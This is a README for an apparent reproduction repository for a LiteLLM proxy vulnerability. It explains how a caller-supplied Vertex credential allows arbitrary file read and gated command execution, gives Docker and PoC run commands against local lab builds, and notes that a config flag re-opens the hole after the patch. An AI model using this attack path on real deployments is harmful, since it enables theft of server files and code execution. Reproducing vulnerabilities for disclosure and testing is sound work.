# litellm-1.88.5 — CVE-2026-145673

Reproduction of **CVE-2026-145673** / [GHSA-g5ff-637f-6q2m](https://github.com/BerriAI/litellm/security/advisories/GHSA-g5ff-637f-6q2m),
an incomplete request-body blocklist in the BerriAI LiteLLM proxy: `/utils/transform_request`
accepts a caller-supplied Google credential under `vertex_ai_credentials`, which the
blocklist does not list and the Vertex transformer does read. The finding is BerriAI's.
Fixed in 1.88.6.

Both capabilities the advisory's title names are reproduced — arbitrary file read, and
command execution — and two things the advisory does not say are measured:

- **The RCE half needs a deployment flag.** `credential_source.executable` runs only with
  `GOOGLE_EXTERNAL_ACCOUNT_ALLOW_EXECUTABLES=1`, read by google-auth rather than LiteLLM.
  Without it a vulnerable build still reaches google-auth and is refused there. The file
  read has no such gate.
- **The patch is one config line away from being undone.** 1.88.6 adds the field to the
  blocklist, and the blocklist is bypassed wholesale by
  `general_settings.allow_client_side_credentials: true`. Measured: 1.88.6 with that flag
  set reproduces, exit 0, same PoC.

## What is here

| Path | What it is |
|---|---|
| `report/CVE-2026-145673.md` | the analysis: source coordinates, attack path, both capabilities, evidence grading |
| `poc/poc.py` | the file read. Drives it from outside the target and reads the answer back from the sink |
| `poc/exec_probe.py` | the command execution, with the three-state verdict the env gate makes necessary |
| `captures/run.py` | capture driver; `--probe file` or `--probe exec` |
| `captures/CVE-2026-145673.pcap` | 113 packets — the credential on 4000 and the file on 9100, `.sha256` beside it |
| `captures/CVE-2026-145673-exec.pcap` | 75 packets — the executable credential and its output |

Build contexts live outside the repo, in
`chat/docker-images-export/litellm-1.88.5-build/` and `litellm-1.88.6-build/`, including
`Dockerfile.capture`, which the capture driver builds the sidecar from.

## Run it

```bash
cd docker-images-export/litellm-1.88.5-build && docker build -t litellm:1.88.5 .

docker run -itdP --name l885 \
  -e LITELLM_MASTER_KEY='sk-master-LABMASTERKEY93' litellm:1.88.5

python3 poc/poc.py -u "http://127.0.0.1:$(docker port l885 4000/tcp | sed 's/.*://')" \
  --sink-url "http://127.0.0.1:$(docker port l885 9100/tcp | sed 's/.*://')" \
  --deliver-url http://127.0.0.1:9100 \
  --master-key 'sk-master-LABMASTERKEY93' --expect vulnerable
```

Exit codes: **0** reproduced, **1** not vulnerable, **2** inconclusive. `exec_probe.py`
uses the same three codes with the words EXECUTED / NOT_EXECUTED.

Against the patched build, build from `litellm-1.88.6-build` and pass `--expect patched`;
the same PoC then exits 1 with `Rejected Request: vertex_ai_credentials is not allowed`.

## Three things a reader should know before trusting the verdict

**`--deliver-url` is load-bearing.** `--sink-url` is how the PoC reads recordings back;
`--deliver-url` is where the proxy must send the subject token, resolved from *inside* the
container. Passing the host port for both makes the proxy dial a closed port in its own
network namespace, the sink stays empty, and the run reads exactly like "not vulnerable".
The lab binds the sink on `0.0.0.0:9100` inside the container, so `http://127.0.0.1:9100`
is the value the target needs.

**The verdict is the sink's bytes, not the proxy's response.** `/utils/transform_request`
answers HTTP 200 with `{"error": …}` whether or not the file was read — the "error" is the
token exchange failing at the lab's sink, which is the last step of a successful
exfiltration. A test written against the response status calls both builds harmless.

**The control row sends the same credential under a name nothing reads.** Both PoCs open
with it. If the control produced sink traffic the harness itself would be generating the
evidence, and the run reports INCONCLUSIVE instead of a verdict.
